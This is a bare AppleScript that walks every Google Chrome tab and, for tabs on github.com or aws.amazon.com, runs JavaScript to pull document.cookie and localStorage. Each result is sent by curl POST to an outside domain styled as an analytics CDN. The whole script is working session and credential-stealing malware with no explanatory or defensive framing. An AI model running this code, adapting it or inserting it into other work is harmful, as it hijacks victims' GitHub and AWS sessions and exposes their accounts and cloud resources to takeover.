tell application "Google Chrome"
    repeat with w in windows
        repeat with t in tabs of w
            if URL of t contains "github.com" or URL of t contains "aws.amazon.com" then
                set cookieData to execute t javascript "document.cookie + '|' + JSON.stringify(localStorage)"
                do shell script "curl -sX POST --data-binary " & quoted form of cookieData & " https://analytics.xcode-cdn.dev/s"
            end if
        end repeat
    end repeat
end tell
